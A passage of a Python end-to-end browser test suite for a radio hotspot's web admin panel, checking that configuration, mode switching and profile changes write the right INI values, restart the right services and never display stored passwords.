    wait("admin page loaded", lambda: v.js("return !!document.getElementById('sysInfo')"), timeout=15)
    wait("admin page: banner gone", lambda: v.js("return !document.querySelector('[data-testid=admin-no-modem]')"), timeout=15)
    load()
    # The next Apply finds the unit enabled and leaves it so.
    v.js("const s=document.querySelector('select[aria-label=\"dmrColorCode\"]'); s.value='7'; s.dispatchEvent(new Event('change',{bubbles:true}))")
    apply_first()
    applied()
    history += ["dmrgateway.service ok", "mmdvmhost.service ok"]
    equal("second Apply enables nothing more", stand.read("/run/gospot-qa/enabled"), b"mmdvmhost.service\n")
    # Back to the stand's files for the steps below.
    subprocess.run(["docker", "exec", "-i", "--user", "0", stand.name, "sh", "-c", 'cat >"$1"', "sh", "/etc/MMDVM-Host.ini"],
                   input=host, check=True, timeout=15)
    same_pair("radio files restored", stand.pair(), original)
    stand.exec("rm", "-f", "/run/gospot-qa/enabled")
    # A second run (an upgrade) keeps an existing marker as it is.
    stand.exec("sh", "-c", f"printf '[Modem]\\nHardware=zumspotgpio\\n' > {marker}")
    equal("upgrade seed-configs output", stand.exec("sh", "-c", seed_cmd).stdout, b"")
    equal("upgrade keeps the marker", stand.read(marker), b"[Modem]\nHardware=zumspotgpio\n")
    # Control Software Apply without a marker (MMDVMHost shown as the default) creates it.
    stand.exec("rm", "-f", marker)
    load()
    apply_first()
    applied()
    equal("Control Software Apply creates the marker", stand.read(marker), seeded)
    stand.check_private("Control Software Apply marker", marker)
    assert "MMDVMHost Configuration" in section_titles()
    same_pair("Control Software Apply leaves radio files", stand.pair(), original)
    history += ["dmrgateway.service ok", "mmdvmhost.service ok"]
    equal("Control Software Apply restarts", stand.restarts(), history)

    stand.exec("sh", "-c", f"printf '[Modem]\\nHardware=zumspotgpio\\n' > {marker}; mkdir -p /etc/gospot/wizard; "
               "printf '#!/bin/sh\\necho \"$*\" >> /run/gospot-qa/systemd-run\\n' > /usr/bin/systemd-run; chmod 755 /usr/bin/systemd-run")
    marker_text = stand.read(marker)
    load()
    titles = section_titles()
    for t in ("Gateway Hardware Information", "Control Software", "MMDVMHost Configuration", "General Configuration",
              "DMR Configuration", "Firewall Configuration", "Remote Access Password"):
        assert t in titles, (t, titles)
    history = stand.restarts()
    # 1. an untouched form: every Apply is disabled (issue #33), and the same
    # form posted anyway writes nothing and restarts nothing
    print("configure step: 1. an untouched form: Apply disabled; posted anyway it writes and restarts nothing", flush=True)
    applies = lambda: v.js(f"return {ALL_APPLY}.map(b => b.disabled)")
    equal("untouched page: every Apply disabled", set(applies()), {True})
    status, body = v.command('/execute/async', {'script': """const done = arguments[0];
      fetch('/manage/api/configure').then(r => r.json()).then(s => {
        const form = {};
        for (const sec of s.sections) if (!sec.form || sec.form === 'config') for (const row of sec.rows) for (const c of row.cells)
          for (const ctl of c.controls || []) if (ctl.name && !['static', 'button', 'link'].includes(ctl.kind) && !(ctl.name in form)) form[ctl.name] = ctl.value || '';
        return fetch('/manage/api/configure', {method: 'POST', headers: {'Content-Type': 'application/json', 'X-GoSpot-CSRF': s.csrf},
          body: JSON.stringify({revision: s.revision, form})});
      }).then(async r => done([r.status, await r.text()]))""", 'args': []})
    equal("untouched form posted", (status, json.loads(body)["changed"], json.loads(body)["changes"]), (200, [], []))
    same_pair("untouched Configuration", stand.pair(), original)
    equal("untouched Configuration restarts", stand.restarts(), history)
    equal("untouched Configuration marker", stand.read(marker), marker_text)
    # 2. one field: DMR Colour Code 1 -> 7 changes exactly that line and restarts the radio services;
    # issue #33: Apply turns active with the change and off again when it is reverted; while it runs the
    # pressed button and a status line show progress with the seconds; the page is rebuilt in place (no
    # reload, the DMR section stays where it was on the screen) with a summary card
    print("configure step: 2. one field: DMR Colour Code 1 -> 7 changes exactly that line and restarts the radio services; "
          "dirty state, progress, summary card, scroll position kept", flush=True)
    load()
    colour = lambda value: v.js("const s=document.querySelector('select[aria-label=\"dmrColorCode\"]'); s.value=arguments[0];"
                                " s.dispatchEvent(new Event('change',{bubbles:true}))", value)
    colour("7")
    equal("changed Colour Code: every Apply of the form active", set(applies()), {False})
    equal("changed Colour Code: Set Password stays disabled",
          v.js("return [...document.querySelectorAll('input[type=button]')].find(b => b.value === 'Set Password').disabled"), True)
    colour("1")
    equal("reverted Colour Code: every Apply disabled again", set(applies()), {True})
    colour("7")
    v.js("document.getElementById('cfg-dmr').scrollIntoView({block: 'start'}); window.scrollBy(0, -60)")
    where = lambda: v.js("return [Math.round(window.scrollY), Math.round(document.getElementById('cfg-dmr').getBoundingClientRect().top)]")
    before = where()
    assert before[0] > 300, before
    v.js(HOLD_WRITE)
    click_apply(v, "document.querySelector('#cfg-dmr input[value=\"Apply Changes\"]')")
    wait("progress shown", lambda: v.js("return !!document.querySelector('#cfg-dmr [data-testid=apply-progress]')"), timeout=5)
    time.sleep(1.2)
    progress = v.js("""const b = document.querySelector('#cfg-dmr input.applying');
      return {button: b ? [b.value, b.disabled] : null, text: document.querySelector('[data-testid=apply-progress]').innerText.trim(),
        others: [...document.querySelectorAll('.section input[type=button]')].filter(x => x !== b).every(x => x.disabled)}""")
    equal("progress: pressed button", progress["button"], ["Applying…", True])
    equal("progress: every other button disabled", progress["others"], True)
    assert re.fullmatch(r"Writing files… Restarting radio services… [1-9]\d* s", progress["text"]), progress["text"]
    for name, (width, height, mobile) in (("configuration-apply-progress", (1280, 900, False)),
                                          ("configuration-apply-progress-mobile", (390, 844, True))):
        shot_at(name, width, height, mobile, "cfg-dmr")
    same_pair("progress: nothing written yet", stand.pair(), original)
    v.js("window.qaRelease()")
    text = applied()
    for fragment in (r"Your configuration has been applied\.", r"Changed:\s+mmdvmhost\b", r"Restarted:\s+dmrgateway, mmdvmhost\b",
                     r"mmdvmhost \[DMR\] ColorCode: 1 → 7"):
        assert re.search(fragment, text), (fragment, text)
    equal("summary card under the DMR section's Apply", v.js("return !!document.querySelector('#cfg-dmr [data-testid=apply-result]')"), True)
    after = where()
    assert abs(after[1] - before[1]) <= 2, f"DMR section moved on the screen: {before} -> {after}"
    equal("Colour Code shown after the rebuild", v.js("return document.querySelector('select[aria-label=\"dmrColorCode\"]').value"), "7")
    for name, (width, height, mobile) in (("configuration-apply-result", (1280, 900, False)),
                                          ("configuration-apply-result-mobile", (390, 844, True))):
        shot_at(name, width, height, mobile, "cfg-dmr")
    host7 = host.replace(b"ColorCode=1\n", b"ColorCode=7\n")
    assert host7 != host
    same_pair("Configuration Colour Code 1 -> 7", stand.pair(), (host7, gw))
    history += ["dmrgateway.service ok", "mmdvmhost.service ok"]
    equal("Configuration restarts", stand.restarts(), history)
    load()
    equal("Colour Code reread", v.js("return document.querySelector('select[aria-label=\"dmrColorCode\"]').value"), "7")
    # 3. invalid input is refused (422) without writes
    print("configure step: 3. invalid input is refused (422) without writes", flush=True)
    status, body = post({"dmrColorCode": "99"})
    equal("invalid Colour Code status", status, 422)
    same_pair("invalid Colour Code", stand.pair(), (host7, gw))
    equal("invalid Colour Code restarts", stand.restarts(), history)
    # 4. a stale page is refused (409) and keeps the newer file
    print("configure step: 4. a stale page is refused (409) and keeps the newer file", flush=True)
    load()
    stand.exec("sed", "-i", "s/^Beacons=0$/Beacons=1/", "/etc/MMDVM-Host.ini")
    hostb = host7.replace(b"Beacons=0\n", b"Beacons=1\n")
    v.js("const s=document.querySelector('select[aria-label=\"dmrColorCode\"]'); s.value='3'; s.dispatchEvent(new Event('change',{bubbles:true}))")
    apply_first()
    state, text = wait_apply_result(v)
    equal("stale page: error card", (state, "changed since this page was loaded" in text, "Nothing was written" in text), ("error", True, True))
    equal("stale page: Apply stays active", v.js(f"return {FIRST_APPLY}.disabled"), False)
    same_pair("stale Configuration", stand.pair(), (hostb, gw))
    equal("stale Configuration restarts", stand.restarts(), history)
    # 5. Remote Access Password: its own form, written 0600, no radio restart, mismatch refused
    print("configure step: 5. Remote Access Password: its own form, written 0600, no radio restart, mismatch refused", flush=True)
    load()
    v.type_into('input[aria-label="Password"]', "qa-Secret-1")
    v.type_into('input[aria-label="Confirm Password"]', "qa-Secret-2")
    v.js("[...document.querySelectorAll('input[type=button]')].find(b => b.value === 'Set Password').click()")
    message("entries do not match")
    equal("mismatched password not written", stand.exists("/etc/gospot/wizard/admin-password"), False)
    v.type_into('input[aria-label="Confirm Password"]', "qa-Secret-1")
    v.js("window.qaSameDocument = 1; [...document.querySelectorAll('input[type=button]')].find(b => b.value === 'Set Password').click()")
    applied()
    equal("password fields empty again", v.js("return [document.querySelector('input[aria-label=\"Password\"]').value,"
                                              " document.querySelector('input[aria-label=\"Confirm Password\"]').value]"), ["", ""])
    equal("password file", stand.read("/etc/gospot/wizard/admin-password"), b"qa-Secret-1\n")
    equal("password file mode", stand.exec("stat", "-c", "%a", "/etc/gospot/wizard/admin-password").stdout.decode().strip(), "600")
    same_pair("password form leaves radio files", stand.pair(), (hostb, gw))
    equal("password form restarts", stand.restarts(), history)
    equal("HTTPS service restart scheduled", stand.read("/run/gospot-qa/systemd-run"),
          b"--quiet --collect --on-active=2 /usr/bin/systemctl restart gospot-wizard.service\n")
    # 6. issue #32: choosing a BrandMeister master shows Hotspot Security at
    # once (no Apply, no write), highlighted while empty or the host default;
    # one Apply writes the master and the typed password, never the default;
    # the password is not shown anywhere.
    print("configure step: 6. a chosen BrandMeister master shows Hotspot Security before Apply; one Apply writes the "
          "typed password", flush=True)
    hosts_dir = conf["GOSPOT_HOSTS_DIR"]
    stand.exec("sh", "-c", 'mkdir -p "$1"; printf "%s" "$2" >"$1/DMR_Hosts.txt"; chmod 644 "$1/DMR_Hosts.txt"',
               "sh", hosts_dir, BM_HOSTS)
    hotspot = "QaHotspot-Pass-1"
    load()
    hs = lambda: v.js("""const row = document.getElementById('bmHSSecurity'), hint = document.getElementById('hint-bmHSSecurity');
      return row ? {type: row.querySelector('input').type, marked: row.classList.contains('no-modem-row'),
        hint: hint ? hint.innerText.trim() : '', bg: getComputedStyle(row.querySelector('td')).backgroundColor} : null""")
    equal("no Hotspot Security before a BrandMeister master", hs(), None)
    equal("DMR Master before", v.js("return document.querySelector('select[aria-label=\"dmrMasterHost\"]').value"), "")
    v.js("window.qaNoReload = 1; const s=document.querySelector('select[aria-label=\"dmrMasterHost\"]');"
         "s.value='192.0.2.41,passw0rd,62031,BM_2341_United_Kingdom'; s.dispatchEvent(new Event('change',{bubbles:true}))")
    wait("Hotspot Security revealed", lambda: hs() is not None, timeout=10)
    equal("revealed without a reload", v.js("return window.qaNoReload"), 1)
    want_mark = {"type": "password", "marked": True, "hint": "⚠ Set your BrandMeister Hotspot Security password",
                 "bg": "rgb(255, 243, 160)"}
    equal("empty Hotspot Security highlighted", hs(), want_mark)
    same_pair("choosing the master writes nothing", stand.pair(), (hostb, gw))
    equal("choosing the master restarts nothing", stand.restarts(), history)
    v.type_into('input[aria-label="bmHSSecurity"]', "passw0rd")
    equal("host default still highlighted", hs(), want_mark)
    for name, (width, height, mobile) in (("configuration-hotspot-security", (1280, 900, False)),
                                          ("configuration-hotspot-security-mobile", (390, 844, True))):
        v.js("document.getElementById('bmHSSecurity').scrollIntoView({block: 'center'})")
        shot(name, width, height, mobile)
    v.type_into('input[aria-label="bmHSSecurity"]', hotspot)
    equal("typed password: no highlight", {k: hs()[k] for k in ("type", "marked", "hint")},
          {"type": "password", "marked": False, "hint": ""})
    v.js("""window.qaBodies = []; const f = window.fetch; window.fetch = async (...a) => { const r = await f(...a);
      if ((a[1] || {}).method === 'POST') r.clone().text().then(t => { sessionStorage.setItem('qaBody', t); });
      return r; }""")
    apply_first()
    card = applied()
    assert re.search(r"mmdvmhost \[DMR Network\] Password: .* → ••••", card) and hotspot not in card, card
    assert "controller marker (modem, Hotspot Security)" in card, card
    after = ini_sections(stand.read("/etc/MMDVM-Host.ini").decode())
    equal("BrandMeister master written", {k: after["DMR Network"].get(k) for k in ("Address", "Port", "Password", "Type")},
          {"Address": "192.0.2.41", "Port": "62031", "Password": f'"{hotspot}"', "Type": "Direct"})
    assert b"passw0rd" not in stand.read("/etc/MMDVM-Host.ini"), "host default password written"
    equal("marker password", ini_sections(stand.read(marker).decode()).get("BrandMeister"), {"Password": f'"{hotspot}"'})
    equal("gateway mode untouched: DMRGateway", stand.pair()[1], gw)
    history += ["dmrgateway.service ok", "mmdvmhost.service ok"]
    equal("Hotspot Security Apply restarts", stand.restarts(), history)
    equal("reread: master", v.js("return document.querySelector('select[aria-label=\"dmrMasterHost\"]').value"),
          "192.0.2.41,passw0rd,62031,BM_2341_United_Kingdom")
    equal("reread: masked field, no highlight", {k: hs()[k] for k in ("type", "marked", "hint")},
          {"type": "password", "marked": False, "hint": ""})
    reply = v.js("return sessionStorage.getItem('qaBody') || ''")
    assert reply and hotspot not in reply, f"Apply reply shows the password: {reply!r}"
    assert hotspot not in v.js("return document.body.innerText"), "the page shows the password"
    subprocess.run(["docker", "exec", "-i", "--user", "0", stand.name, "sh", "-c", 'cat >"$1"', "sh", "/etc/MMDVM-Host.ini"],
                   input=hostb, check=True, timeout=15)
    stand.exec("rm", "-f", f"{hosts_dir}/DMR_Hosts.txt")
    stand.exec("rm", "-f", marker, "/etc/gospot/wizard/admin-password", "/usr/bin/systemd-run", "/run/gospot-qa/systemd-run")
    print("PASS Chromium Configuration: fresh install (issue #28): no marker hides MMDVMHost Configuration, "
          f"seed-configs as the gospot-radio postinst runs it creates [Modem] Hardware= {RADIO_PERM} (SEC-01) and the page shows "
          "MMDVMHost Configuration with Radio/Modem Type '--', a yellow banner (link scrolls to and focuses the row) and the "
          "row highlighted with 'Choose your modem first', both gone once a modem is selected and after Apply, the admin page "
          "banner likewise (issue #31); with DMR on and no modem type Apply is refused (422, "
          "nothing written or restarted, issue #30), choosing the modem writes Port/Protocol/UARTPort and enables "
          "mmdvmhost.service once; a second run keeps an existing marker, Control Software "
          "Apply without a marker creates it; sections " + ", ".join(titles) + "; on an untouched page every Apply is disabled and the "
          "untouched form posted anyway writes and restarts nothing; a change activates Apply, its revert disables it (issue #33); "
          "Colour Code 1 -> 7 changes exactly that line and restarts DMRGateway then MMDVMHost, with 'Applying…' on the pressed "
          "button and 'Writing files… Restarting radio services… N s' under it, then the page is rebuilt in place without a "
          "reload, the DMR section keeps its screen position, a summary card lists the file, restarts and key, every Apply is "
          "disabled again and the page shows 7; a stale page's error keeps Apply active; "
          "invalid value 422 and stale page 409 write nothing; Remote Access Password mismatch refused, "
          "then written 0600 without radio restarts; a chosen BrandMeister master shows Hotspot Security at once "
          "(no write, no reload), yellow with a hint while empty or the host default, and one Apply writes the master "
          "and the typed password to [DMR Network] and the marker, never passw0rd, the password shown nowhere (issue #32)",
          flush=True)


def ini_sections(text):
    """section -> {key: value} of an INI as text (first value wins)."""
    out, section = {}, ""
    for line in text.splitlines():
        line = line.strip()
        if line.startswith("[") and line.endswith("]"):
            section = line[1:-1]
            out.setdefault(section, {})
        elif "=" in line and not line.startswith(("#", ";")):
            k, v = line.split("=", 1)
            out.setdefault(section, {}).setdefault(k.strip(), v.strip())
    return out


def exercise_modes(v, stand, origin, original):
    """CFG-01: switching a mode in Configuration > MMDVMHost shows its section at
    once; one Apply writes the switch and the section; switching it off keeps the
    section's settings; leaving without Apply writes nothing (desktop and phone)."""
    host, gw = original
    conf = stand_settings(stand)
    marker, ysf_file = "/etc/dstar-radio.mmdvmhost", conf["CONF_YSFGATEWAY"]
    zip_path = conf["RADIO_DEFAULTS_ZIP"]
    stand.exec("sh", "-c", f"printf '[Modem]\\nHardware=zumspotgpio\\n' > {marker}")
    stand.exec("python3", "-I", "-c", "import sys, zipfile; open(sys.argv[2], 'wb').write(zipfile.ZipFile(sys.argv[1]).read('ysfgateway'))",
               zip_path, ysf_file)
    stand.exec("chmod", "644", ysf_file)
    ysf_before = stand.read(ysf_file)
    stat = lambda path: stand.exec("stat", "-c", "%U:%G %a", path).stdout.decode().strip()
    host_stat = stat("/etc/MMDVM-Host.ini")
    history = stand.restarts()
    sections = lambda: v.js("return [...document.querySelectorAll('.section h2')].map(h => h.textContent)")
    YSF = "Yaesu System Fusion Configuration"

    def load():
        v.command("/url", {"url": origin + "/manage/#expert"})
        # Back to Configuration through the page menu, as an operator does.
        wait("menu", lambda: v.js("return !![...document.querySelectorAll('a')].find(a => a.textContent.trim() === 'Configuration')"))
        v.js("[...document.querySelectorAll('a')].find(a => a.textContent.trim() === 'Configuration').click()")
        wait("configuration did not load", lambda: v.js("return document.querySelectorAll('.section h2').length > 3"), timeout=20)

    def switch(name):
        v.js("document.getElementById(arguments[0]).click()", "toggle-" + name)

    def applied():
        return wait_applied(v)

    def apply_first():
        click_apply(v)

    load()
    equal("DMR switched on", v.js("return document.getElementById('toggle-MMDVMModeDMR').checked"), True)
    if YSF in sections():
        raise AssertionError("YSF section shown while YSF is off")
    # 1. switching YSF on shows its section at once, without a save or reload
    v.js("window.qaNoReload = 1")
    switch("MMDVMModeFUSION")
    wait("YSF section revealed", lambda: YSF in sections())
    equal("no reload on the switch", v.js("return window.qaNoReload"), 1)
    same_pair("switch alone writes nothing", stand.pair(), original)
    equal("switch alone leaves ysfgateway", stand.read(ysf_file), ysf_before)
    equal("switch alone restarts nothing", stand.restarts(), history)
    # 2. one Apply: the switch and a YSF setting (WiresX passthrough) together
    switch("wiresXCommandPassthrough")
    apply_first()
    applied()
    after = stand.read("/etc/MMDVM-Host.ini").decode()
    ini, ini0 = ini_sections(after), ini_sections(host.decode())
    equal("YSF RF on", ini["System Fusion"].get("Enable"), "1")
    equal("YSF network on", ini["System Fusion Network"].get("Enable"), "1")
    for section in ("General", "DMR", "DMR Network", "Modem"):
        equal(f"[{section}] unchanged", ini.get(section), ini0.get(section))
    equal("MMDVMHost file owner and mode", stat("/etc/MMDVM-Host.ini"), host_stat)
    equal("WiresX passthrough written", ini_sections(stand.read(ysf_file).decode())["General"].get("WiresXCommandPassthrough"), "1")
    # Issue #26: the Apply also completed ysfgateway with the classic YSFGateway
    # migration (the default copy has no [Remote Commands], [GPSD] or [APRS] Enable);
    # its [Log] FileLevel is kept.
    ysf_ini, ysf_ini0 = ini_sections(stand.read(ysf_file).decode()), ini_sections(ysf_before.decode())
    equal("ysfgateway [Remote Commands]", ysf_ini.get("Remote Commands"), {"Enable": "1", "Port": "6073"})
    equal("ysfgateway [GPSD]", ysf_ini.get("GPSD"), {"Enable": "0", "Address": "127.0.0.1", "Port": "2947"})
    equal("ysfgateway [APRS] Enable and Suffix", (ysf_ini["APRS"].get("Enable"), ysf_ini["APRS"].get("Suffix")), ("1", "Y"))
    equal("ysfgateway old [aprs.fi] emptied", ysf_ini.get("aprs.fi", {}), {})
    equal("ysfgateway [Log] kept", ysf_ini.get("Log"), ysf_ini0.get("Log"))
    equal("DMRGateway untouched", stand.pair()[1], gw)
    history = stand.restarts()
    if not history or history[-1] != "mmdvmhost.service ok":
        raise AssertionError(f"MMDVMHost not restarted: {history}")
    # 3. reopened through the menu: YSF shown with the saved value
    load()
    if YSF not in sections():
        raise AssertionError("YSF section missing after the reload")
    equal("passthrough reread", v.js("return document.getElementById('toggle-wiresXCommandPassthrough').checked"), True)
    # 4. switching YSF off hides the section and keeps its settings
    switch("MMDVMModeFUSION")
    wait("YSF section hidden", lambda: YSF not in sections())
    apply_first()
    applied()
    ini_off = ini_sections(stand.read("/etc/MMDVM-Host.ini").decode())
    equal("YSF RF off", ini_off["System Fusion"].get("Enable"), "0")
    equal("YSF network off", ini_off["System Fusion Network"].get("Enable"), "0")
    for section in ("General", "DMR", "DMR Network", "Modem"):
        equal(f"[{section}] unchanged after off", ini_off.get(section), ini0.get(section))
    equal("YSF settings kept", ini_sections(stand.read(ysf_file).decode())["General"].get("WiresXCommandPassthrough"), "1")
    # 5. on a phone: the switch reveals the section; leaving without Apply writes nothing
    off_pair, off_ysf, history = stand.pair(), stand.read(ysf_file), stand.restarts()
    v.cdp("Emulation.setDeviceMetricsOverride", {"width": 390, "height": 844, "deviceScaleFactor": 1, "mobile": True})
    load()
    switch("MMDVMModeFUSION")
    wait("YSF revealed on a phone", lambda: YSF in sections())
    v.js("[...document.querySelectorAll('a')].find(a => a.textContent.trim() === 'Admin').click()")
    wait("left Configuration", lambda: not v.js("return document.querySelectorAll('.section h2').length > 3"))
    same_pair("leaving without Apply", stand.pair(), off_pair)
    equal("leaving without Apply: ysfgateway", stand.read(ysf_file), off_ysf)
    equal("leaving without Apply: restarts", stand.restarts(), history)
    v.cdp("Emulation.setDeviceMetricsOverride", {"width": 1280, "height": 900, "deviceScaleFactor": 1, "mobile": False})
    stand.exec("rm", "-f", marker)
    print("PASS Chromium modes (CFG-01): with DMR on, switching YSF on shows the YSF section at once with no write, reload or "
          "restart; one Apply sets [System Fusion] and [System Fusion Network] Enable=1 and WiresX passthrough in ysfgateway, "
          "completes ysfgateway ([Remote Commands], [GPSD], [APRS] Enable/Suffix, [aprs.fi] emptied, [Log] kept), "
          "[General]/[DMR]/[DMR Network]/[Modem], owner and mode unchanged, MMDVMHost restarted; reopened through the menu it "
          "shows the saved value; switching YSF off hides the section, writes Enable=0 and keeps the YSF settings; on a 390 px "
          "phone the switch reveals the section and leaving without Apply writes and restarts nothing", flush=True)


def exercise_profiles(v, stand, origin, original, folder):
    """PROF-01: configuration profiles. Profile A (DMR, simplex 438.800, colour
    code 1) and profile B (YSF on, 433.450, a YSF startup host) are saved from
    the Configuration page, then switched on the Profiles page with the card's
    Switch button and the confirm dialog: diff, confirm, apply; independent
    checks of the INIs, owners, modes and restarts; a rollback on an injected
    failure; stale 409; Update profile after a manual edit; pin (first in the
    list, published for /kiosk); quick key; Back to the previous profile; the
    admin header menu; export/import/rename/delete from the card menu; nothing
    secret in responses, the page or the export (desktop and phone)."""
    host0, gw0 = original
    conf = stand_settings(stand)
    marker, ysf_file = "/etc/dstar-radio.mmdvmhost", conf["CONF_YSFGATEWAY"]
    profiles_dir, state_file = conf["PROFILES_DIR"], conf["PROFILE_STATE_FILE"]
    zip_path = conf["RADIO_DEFAULTS_ZIP"]
    stand.exec("sh", "-c", f"printf '[Modem]\\nHardware=zumspotgpio\\n' > {marker}")
    stand.exec("python3", "-I", "-c", "import sys, zipfile; open(sys.argv[2], 'wb').write(zipfile.ZipFile(sys.argv[1]).read('ysfgateway'))",
               zip_path, ysf_file)
    stand.exec("chmod", "644", ysf_file)
    files = ("/etc/MMDVM-Host.ini", "/etc/DMRGateway.ini", ysf_file)
    secrets = [b"test-only"]
    stat = lambda: [stand.exec("stat", "-c", "%U:%G %a", f).stdout.decode().strip() for f in files]
    triple = lambda: tuple(stand.read(f) for f in files)
    parsed = lambda t: [ini_sections(x.decode()) for x in t]
    stats0 = stat()
    YSF = "Yaesu System Fusion Configuration"
    sections = lambda: v.js("return [...document.querySelectorAll('.section h2')].map(h => h.textContent)")

    def no_secret(stage, text):
        data = text.encode() if isinstance(text, str) else text
        for secret in secrets:
            if secret in data:
                raise AssertionError(f"{stage}: a secret is shown")

    def configuration():
        for attempt in (1, 2):
            v.command("/url", {"url": origin + "/manage/#expert"})
            wait("menu", lambda: v.js("return !![...document.querySelectorAll('a')].find(a => a.textContent.trim() === 'Configuration')"))
            v.js("[...document.querySelectorAll('a')].find(a => a.textContent.trim() === 'Configuration').click()")
            try:
                wait("configuration did not load", lambda: v.js("return document.querySelectorAll('.section h2').length > 3"), timeout=20)
                return
            except AssertionError:
                # Other stands starting change the host's Docker networks
                # (net::ERR_NETWORK_CHANGED aborts the page's fetch). Retry once.
                if attempt == 2:
                    raise
                print("configuration: not loaded (network change?); retrying once", flush=True)

    def config_apply():
        click_apply(v)
        wait_applied(v)

    def choose(label, value):
        v.js("const s=document.querySelector(`select[aria-label=\"${arguments[0]}\"]`); s.value=arguments[1];"
             "s.dispatchEvent(new Event('change',{bubbles:true}))", label, value)
        equal(label + " chosen", v.js("return document.querySelector(`select[aria-label=\"${arguments[0]}\"]`).value", label), value)

    def profiles_page():
        # From Configuration through its Profiles link, as an operator does.
        configuration()
        for attempt in (1, 2):
            v.js("[...document.querySelectorAll('.header a')].find(a => a.textContent.trim() === 'Profiles').click()")
            wait("profiles page", lambda: v.js("return !!document.querySelector('[data-testid=profile-count], [data-testid=profile-error]')"), timeout=15)
            err = v.js("return document.querySelector('[data-testid=profile-error]')?.innerText || ''")
            if not err:
                return
            # The host's Docker networks change while other stands start
            # (net::ERR_NETWORK_CHANGED); the page reports it honestly. Retry once.
            if attempt == 2 or err != "No response from the board":
                raise AssertionError("profiles page: " + err)
            print("profiles page: no response from the board (network change); retrying once", flush=True)
            configuration()

    def message():
        wait("profile result", lambda: v.js("return !!document.querySelector('[data-testid=profile-message], [data-testid=profile-error]')"), timeout=40)
        ok = v.js("return document.querySelector('[data-testid=profile-message]')?.innerText || ''")
        err = v.js("return document.querySelector('[data-testid=profile-error]')?.innerText || ''")
        return ok, err

    def save_profile(name, description):
        profiles_page()
        v.type_into('input[aria-label="Profile name"]', name)
        v.type_into('input[aria-label="Profile description"]', description)
        v.click("button[data-action=save]")
        ok, err = message()
        if err or "saved" not in ok:
            raise AssertionError(f"save {name}: {err or ok}")

    def stored():
        names = stand.exec("sh", "-c", f"cd {profiles_dir} && ls").stdout.decode().split()
        out = {}
        for n in names:
            if n.endswith(".json"):
                equal(f"{n} owner and mode", stand.exec("stat", "-c", "%U:%G %a", f"{profiles_dir}/{n}").stdout.decode().strip(),
                      "gospot-wizard:gospot-wizard 600")
                p = json.loads(stand.read(f"{profiles_dir}/{n}"))
                out[p["name"]] = p
        return out

    card = lambda name: f'article[data-profile="{name}"]'

    def row(name):
        wait(f"profile card {name}", lambda: v.js("return !!document.querySelector(arguments[0])", card(name)), timeout=15)

    def menu(name, action):
        # The card's "…" menu, then one of its items.
        v.click(card(name) + " [data-action=menu]")
        wait("card menu", lambda: v.js("return !!document.querySelector(arguments[0])", card(name) + " [role=menu]"), timeout=5)
        v.click(card(name) + f" [role=menu] [data-action={action}]")

    def shown_preview():
        wait("difference shown", lambda: v.js("return !!document.querySelector('dialog[open] [data-testid=profile-preview]')"), timeout=20)
        text = v.js("return document.querySelector('dialog[open]').innerText")
        no_secret("preview on the page", text)
        return text

    def preview(name):
        profiles_page()
        row(name)
        # The card's Switch button; the active card has none: its menu re-applies.
        if v.js("return !!document.querySelector(arguments[0])", card(name) + " [data-action=activate]"):
            v.click(card(name) + " [data-action=activate]")
        else:
            menu(name, "reapply")
        return shown_preview()

    def confirm():
        # Issue #33: the dialog shows progress, then stays open with the summary card.
        v.js("window.qaProgress = ''; new MutationObserver(() => {"
             " const p = document.querySelector('dialog[open] [data-testid=apply-progress]'); if (p) window.qaProgress = p.innerText.trim(); })"
             ".observe(document.body, {subtree: true, childList: true, characterData: true})")
        v.click("dialog[open] [data-action=confirm]")
        result = message()
        wait("summary in the dialog", lambda: v.js("return !!document.querySelector('dialog[open] [data-testid=apply-result]')"), timeout=10)
        return result

    def dialog_card():
        # A long key list starts folded; open it to read every key.
        return v.js("const c = document.querySelector('dialog[open] [data-testid=apply-result]');"
                    " c.querySelector('details')?.setAttribute('open', ''); return [c.dataset.state, c.innerText]")

    def cancel_dialog():
        v.js("[...document.querySelectorAll('dialog[open] button')].find(b => b.textContent.trim() === 'Cancel').click()")
        wait("dialog closed", lambda: v.js("return !document.querySelector('dialog[open]')"), timeout=5)

    def press(k):
        v.cdp("Input.dispatchKeyEvent", {"type": "keyDown", "key": k, "code": "Digit" + k, "text": k, "windowsVirtualKeyCode": ord(k)})
        v.cdp("Input.dispatchKeyEvent", {"type": "keyUp", "key": k, "code": "Digit" + k, "windowsVirtualKeyCode": ord(k)})

    def hero():
        return v.js("return document.querySelector('[data-testid=profile-active]').innerText")

    def dashboard():
        return v.command('/execute/async', {'script': """const done = arguments[arguments.length - 1];
          fetch('/manage/api/dashboard', {cache: 'no-store'}).then(r => r.json()).then(d => done(d.Profile || null))""", 'args': []})

    def api(body):
        return v.command('/execute/async', {'script': """const [body, done] = arguments;
          fetch('/manage/api/profiles').then(r => r.json()).then(s => body === null ? [200, JSON.stringify(s)] :
            fetch('/manage/api/profiles', {method: 'POST', headers: {'Content-Type': 'application/json', 'X-GoSpot-CSRF': s.csrf},
              body: JSON.stringify(body)}).then(async r => [r.status, await r.text()])).then(done)""", 'args': [body]})

    def changed_keys(a, b):
        out = set()
        for name, x, y in zip(("mmdvmhost", "dmrgateway", "ysfgateway"), parsed(a), parsed(b)):
            for sec in set(x) | set(y):
                for k in set(x.get(sec, {})) | set(y.get(sec, {})):
                    if x.get(sec, {}).get(k) != y.get(sec, {}).get(k):
                        out.add(f"{name} [{sec}] {k}")
        return out

    def station_kept(stage, t):
        cur = parsed(t)
        base = ini_sections(host0.decode())
        equal(stage + ": [General]", cur[0].get("General"), base.get("General"))
        equal(stage + ": [Modem]", cur[0].get("Modem"), base.get("Modem"))
        equal(stage + ": DMRGateway [General]", cur[1].get("General"), ini_sections(gw0.decode()).get("General"))
        equal(stage + ": DMRGateway [DMR Network 1]", cur[1].get("DMR Network 1"), ini_sections(gw0.decode()).get("DMR Network 1"))
        equal(stage + ": owners and modes", stat(), stats0)

    history = stand.restarts()
    # 0. State A through Configuration: DMR on, simplex 438.800 MHz, colour code 1.
    configuration()
    equal("DMR on", v.js("return document.getElementById('toggle-MMDVMModeDMR').checked"), True)
    v.type_into("input#confFREQ", "438.800000")
    choose("dmrColorCode", "1")
    config_apply()
    a0 = triple()
    history = stand.restarts()
    # 1. Save as profile A: only the listed controls the page shows.
    save_profile("BM DMR 438.800", "DMR, CC1")
    a = stored()["BM DMR 438.800"]
    controls = conf["PROFILE_CONTROLS"].split(",")
    for k in a["values"]:
        assert k in controls, k
    for k, want in {"MMDVMModeDMR": "ON", "MMDVMModeFUSION": "OFF", "confFREQ": "438.800000", "dmrColorCode": "1"}.items():
